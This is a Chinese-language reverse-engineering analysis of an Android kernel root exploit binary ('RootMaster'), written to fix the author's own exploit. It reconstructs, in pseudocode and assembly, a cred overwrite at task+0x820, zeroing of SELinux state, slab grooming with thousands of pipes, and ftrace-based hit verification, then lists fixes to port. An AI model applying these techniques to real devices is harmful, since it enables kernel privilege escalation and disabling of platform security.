# RootMaster `.fast.bin` 逆向还原

> 目标文件：`assets/e98260/engines/6.6.118-android15-8-gf72a02f47f4b-abogki551678766-4k.fast.bin`
> 463,320 字节，AArch64 静态 EXEC，剥符号但段表完整
> 工具：`llvm-objdump-18`

## 一、文件结构

```
.rodata        addr=0x200310  off=0x310   size=0x8720
.text          addr=0x21ba40  off=0x1aa40 size=0x51940
.data.rel.ro   addr=0x26e3a0  off=0x6c3a0 size=0xcc0
.init_array    addr=0x26f060  off=0x6d060 size=0x20
.got           addr=0x26f080  off=0x6d080 size=0x188
.data          addr=0x270220  off=0x70220 size=0xbb4
```

vaddr = file_off + 0x200000

## 二、关键函数定位

| 地址 | 作用 | 判定依据 |
|---|---|---|
| `0x21c760`–`0x21d114` | **fake 主流程**（约 2.4 KB） | 六条关键日志字符串的引用点全落在此区间 |
| `0x21dd90` | `fatal_log(msg)` | 打印后进入 `0x21d10c` 死循环 |
| `0x21ddbc` | `stage_write(target, mode, what, ...)` | 被 fake_cred / selinux / fake_uid 反复调用 |
| `0x21df40` | `read_panic_on_warn()` | 读 `/proc/sys/kernel/panic_on_warn`，失败返回 -1 |
| `0x21d114` | `logf(fmt, ...)` | 普通日志 |
| `0x21d10c` | `park_forever()` | `b 0x21d10c` 自跳 |

## 三、还原出的 fake 主流程

```c
/* 0x21c760 */
void run_fake_stage(void)
{
    /* ---- 1. selinux 清零（注意：这是第一步） ---- */
    /* 0x21c76c: x8 = g_selinux_state; x23 = 0xffffffc08237xxxx 掩码 */
    /* 0x21c770: x2 = x8 + 7 */
    if (stage_write(SELINUX_STATE + slide - 7, 0, "selinux"))   /* 0x21c774 */
        fatal_log("selinux write failed");                       /* 0x21d0d0 */

    /* ---- 2. fake_uid 修补 ---- */
    if (stage_write(fake_A + 8, 0, "fake_uid"))                  /* 0x21c7b8 */
        fatal_log("fake uid fix failed");                        /* 0x21d0e8 */

    /* ---- 3. 读 /proc/self/status 拿 Cap 信息 ---- */
    snprintf(buf, 64, "/proc/%d/status", getpid());              /* 0x21c7c0 */
    f = fopen(buf, "r");                                         /* 0x21c7d8 */
    /* 逐行匹配 "Cap"/"Seccomp" 前缀（movk 拼出 0x3a644955 "d:Cap" 等） */

    /* ---- 4. 唤醒子进程 ---- */
    if (write(go_fd, "A", 1) != 1)                               /* 0x21c8d0 */
        logf("[!] child wake write failed\n");                   /* 0x21c8f0 */

    /* ---- 5. 等子进程回报（10 秒） ---- */
    pollfd pf = { .fd = st_fd, .events = POLLIN };               /* 0x21c910 */
    if (poll(&pf, 1, 10000) > 0) {
        n = read(st_fd, &rep, 32);                               /* 0x21c928 */
        if (n == 32 && rep.magic == 0x50474552 /* "REGP" */) {
            logf("[+] child report uid=%d euid=%d setresuid(0,0,0)=%d "
                 "errno=%d resuid=%d/%d/%d\n", ...);             /* 0x21c974 */
            if (rep.ruid | rep.reuid)
                logf("[!] child did not reach euid 0\n");        /* 0x21c988 */
        } else
            logf("[!] child report missing (n=%zd)\n", n);       /* 0x21c9a8 */
    }
}
```

## 四、最关键的三点差异

### 1. `panic_on_warn` 拿不到地址就放弃

```c
/* 0x21d0dc */
fatal_log("panic_on_warn=1 but address unknown");
```

`read_panic_on_warn()` 返回 `-1` 表示读不到。RootMaster 的处理是：

- 如果 `panic_on_warn == 1` 但**地址未知** → 直接 `fatal_log` + `park_forever`
- **绝不带着不确定的地址去写内核**

我们的实现相反：读不到就按「可能是开的」硬写，结果写到错误位置。

### 2. 失败一律 `park_forever`，不继续

```c
0x21d10c:  b 0x21d10c      /* 死循环 */
```

每一个失败分支（`selinux write failed`、`fake uid fix failed`、
`child task not leaked`、`panic_on_warn=1 but address unknown`）都走
`fatal_log` → `park_forever`。

**不带着脏状态往下跑。** 我们的实现常常 `logf` 一句就继续。

### 3. selinux 清零是**第一步**，不是最后

```c
0x21c774:  stage_write(selinux_state + slide - 7, 0, "selinux")   ← 最先
0x21c7b8:  stage_write(fake_A + 8, 0, "fake_uid")                 ← 其次
```

我之前根据 TimerRoot（OPPO 机型）的注释把 selinux 挪到最后，方向反了。

## 五、其他发现

### `slab_own != 31` 是硬性检查

```
[-] plant%d slab_own=%d != 31 (lost records); retryable
```

我们算的 `0x2000 / 0x108 = 31` 是对的。

### 有 SELFTEST 机制

```
[+] plant%d SELFTEST target=A_alias=%#llx (was %#llx)
[+] plant%d padding dropped, releasing the burst
[+] plant%d slab padding=%d
```

它在 plant 之后**自检写入是否真的生效**，再决定是否继续。我们没有这一步。

### MTE 处理

```
Failed to create MTE downgrade timer: %m
Failed to arm MTE downgrade timer: %m
```

处理了 ARM MTE（内存标记扩展）。

## 六、对 DikSU 的可移植结论

**不需要用它的二进制**，但有三条做法值得直接移植：

1. **`panic_on_warn` 未知就放弃** —— 加一个 `if (pow == 1 && !addr) park()`
2. **失败不继续** —— 所有 `logf("... failed")` 之后改成 `park_forever()`
3. **selinux 放第一步** —— 恢复原始顺序

第 3 条与我之前的改动冲突。原始 YuKongA 版本就是 selinux 在前，
我按 OPPO 机型的注释改了顺序，可能是错的。

## 七、复现命令

```bash
# 反汇编整个 fake 主流程
llvm-objdump-18 -d --no-show-raw-insn \
  --start-address=0x21c760 --stop-address=0x21d114 \
  6.6.118-android15-8-gf72a02f47f4b-abogki551678766-4k.fast.bin

# 提取字符串
strings -n 6 *.bin | grep -E "^\[|failed|unknown"

# 字符串 vaddr = file_off + 0x200000
```

---

# 第二轮：深入机制分析

## 8. `stage_write` 的真实结构（0x21ddbc–0x21df3c）

```c
int stage_write(u64 target, int mode, const char *what, void *raw, plant_res *out)
{
    for (int attempt = 1; attempt <= 3; attempt++) {     /* w4 = 1,2,3 */
        logf("[+] stage %s target=%#llx mode=%s attempt=%d\n",
             what, target, mode == 2 ? "fake" : "zero", attempt);
        run_plant_impl(target, /*tag=*/1, mode, raw, &r);  /* 0x21dfb8 */
        if (r.ok) {
            if (out) *out = r;
            return 0;
        }
        if (!r.retry) return -1;
    }
    logf("[-] stage %s exhausted retries\n", what);
    return -1;
}
```

**与我们实现一致**：三次重试、`r.ok` 判定、`r.retry` 决定是否继续。

## 9. `fake_cred` 调用点的精确形式（0x21c70c–0x21c73c）

```asm
21c710:  ldr  x8, [x25, #0x30]     ; x8 = g_child_task
21c714:  cbz  x8, 0x21d0ac        ; 空 → fatal("child task not leaked")
21c724:  add  x0, x8, #0x820      ; target = g_child_task + 0x820
21c72c:  mov  w1, #0x2            ; mode = 2 (fake)
21c71c:  x2 = "fake_cred"
21c738:  bl   0x21ddbc            ; stage_write(...)
21c73c:  cbnz w0, 0x21d0b8       ; 失败 → fatal("fake cred write failed")
```

`0x820` 与我们的 `OFF_TASK_CRED` 完全一致。

## 10. `selinux_state - 7` 是编译期硬编码

```asm
21c74c:  mov  x23, #-0x5cb7          ; 0xffffffffffffa349
21c758:  movk x23, #0x8237, lsl 16   ; 0xffffffff8237a349
21c764:  movk x23, #0xffc0, lsl 32   ; 0xffffffc08237a349
21c76c:  add  x8, x8, x23            ; x8 = slide_base + (selinux_state - 7)
21c78c:  add  x0, x8, x23
21c790:  bl   0x21ddbc               ; stage_write(x23 + slide, 0, "selinux")
```

**确认 `-7` 不是笔误**，是编译期常量。注意日志打印用 `x23 + 7`
（`0x21c770: add x2, x8, #0x7`），即打印 `selinux_state` 本身，而写入用 `x23`。

## 11. 二进制安全特性

- 启用 PAC（`paciasp`/`autiasp`）与 BTI（`bti c`/`bti j`），共 3025 处
- 有 `SELFTEST` 机制（`0x228734` 引用），在 plant 后自检写入是否生效
- 有 `padding dropped` / `slab padding` 处理（`0x20255b` / `0x203ea1`）

## 12. 当前结论

**已确认一致的**：`stage_write` 结构、`fake_cred` 的 `task+0x820`、`mode=2`、
三次重试逻辑、`selinux_state - 7`。

**已确认的顺序**：
```
fake_cred  →  selinux  →  panic_on_warn 门禁  →  fake_uid
```

**尚未确认的（需要进一步逆向）**：
- `SELFTEST` 具体在哪个阶段、判定什么
- `slab padding` 如何计算
- `run_plant_impl`（`0x21dfb8`）内部与我们实现的差异

在没有确认这些之前，**不应再改代码**——之前的反复微调正是因为跳过了这一步。

---

# 第三轮：run_plant_impl 内部（0x21dfb8–0x21efb4）

## 13. 函数结构

```
0x21dfb8  序言，栈 0x290
0x21e01c  循环创建 4650 个 pipe（0x122a）
0x21e04c  log("[+] plant%d pipe ...")
0x21e060  pipe x3（ready/ack/tid）
0x21e0d8  fork()                       ← 0x228cc4
0x21e0e4  子进程分支 → 0x21ef14
0x21e100  read(ready_p, &ch, 1)        ← 等子进程就绪
0x21e118  trace_start()                ← 0x21efb8
0x21e120  write(ack_p, "A", 1)
0x21e148  read(tid_p, &etid, 4)
0x21e170  wait_zombie(T)               ← 0x21f77c
0x21e224  log("[+] plant%d target=%d etid=%d code=%d status=%d")
0x21e248  检查 si_code == 2 (CLD_KILLED)
0x21e254  扫描 ftrace 收集 timer 记录
0x21e340  算 slab_own
0x21e478  cmp slab_own, #0x1f          ← 必须精确等于 31
0x21e570  构造 payload
```

## 14. 扫描 timer 记录时的四重校验（0x21e2e8）

```asm
21e2e8:  ldur w15, [x12, #-0x10]     ; type
21e2ec:  cmp  w15, w11              ; == g_t_page_alloc
21e2f0:  b.ne 跳过
21e2f4:  ldur w15, [x12, #-0xc]     ; pfn
21e2f8:  cmp  w15, w26              ; == 目标 pfn
21e2fc:  b.ne 跳过
21e300:  ldur x15, [x12, #-0x8]     ; site
21e308:  and  x16, x15, #0x1fffff
21e30c:  cmp  x16, x13              ; == 0x195d9c (TIMER_SITE_LOW21)
21e310:  b.ne 跳过
21e314:  ldr  x16, [x12, #0x8]
21e318:  cmp  x16, #0x108           ; req == TIMER_ALLOC
21e31c:  b.ne 跳过
21e320:  ldr  x16, [x12, #0x10]
21e324:  cmp  x16, #0x108           ; alloc == TIMER_ALLOC
21e328:  b.ne 跳过
```

**我们的 `scan_page_alloc_ours` 只检查 pfn + order + pid，没有校验
`site_low21` 和 `alloc == 0x108`。**

这意味着我们会把「碰巧同 pfn 的其它分配」当成命中 —— 这正是之前
`hit=1` 但实际写错页的根源。

## 15. slab_own 算法（0x21e3a4）

```asm
21e3a4:  ldur w12, [x11, #-0x20]    ; type == g_t_page_alloc
21e3b0:  ldur w12, [x11, #-0x1c]    ; pfn == 目标 pfn
21e3bc:  ldur x12, [x11, #-0x8]     ; req == 0x108
21e3c8:  ldr  x12, [x11]            ; alloc == 0x108
21e3d4:  ldur x12, [x11, #-0x10]    ; ptr
21e3d8:  and  x12, x12, #0xffffffffffffe000   ; 页基址
21e3dc:  cmp  x12, x13              ; == victim slab 基址
21e3e0:  cinc w14, w14, eq          ; slab_own++
```

**同样四重校验**（type/pfn/req/alloc）+ 页基址比对。

## 16. 硬性要求 slab_own == 31

```asm
21e478:  cmp  w23, #0x1f            ; 0x1f = 31
21e47c:  b.ne 0x21e520             ; 不等 → log("[!] slab_own != 31") → 放弃
```

`0x21e524` 的字符串是 `[-] plant%d slab_own=%d != 31 (lost records); retryable`。

我们写的是 `if (slab_own < 31) retry`，即 ≥31 就接受。虽然 31 是上限、
实际等价，但**语义不同**：它明确要求「记录一条没丢」。

## 17. payload 构造（0x21e570）

```asm
21e57c:  memset(payload, 0, 8192)          ; 0x268660
21e580:  cmp  w28, #0x1                    ; mode == 1 ?
21e58c:  str  x28, [x24, x23]              ; 仅 mode==1 时写 payload[off]
21e590:  add  x8, x24, x23
21e594:  str  x27, [x8, #0x10]             ; payload[off+0x10] = target
```

注意 `mode == 1` 才写 `payload[off]`（parent），其它 mode 保持 0。
这与我们的 `build_payload(buf, off, parent, target)` 一致。

## 18. 结论：真正的差异在哪

| 项目 | RootMaster | 我们 | 影响 |
|---|---|---|---|
| **扫描校验** | type+pfn+**site**+**alloc×2** | type+pfn+order+pid | **我们把错误页当成命中** |
| slab_own | **== 31** | ≥ 31 | 语义差异，实际等价 |
| payload | memset + 写 parent/target | 同 | 一致 |
| 重试 | 3 次 | 3 次 | 一致 |

**最可能的根因是第 1 项**：`scan_page_alloc_ours` 缺少 `site_low21`
和 `alloc == 0x108` 校验，导致 `hit=1` 时拿到的页并不是 victim slab，
payload 写进了无关内存 —— 于是 `hit=1` 之后立刻崩。

这一项有明确的反汇编证据，且能解释「每次都崩在 hit=1 之后」。
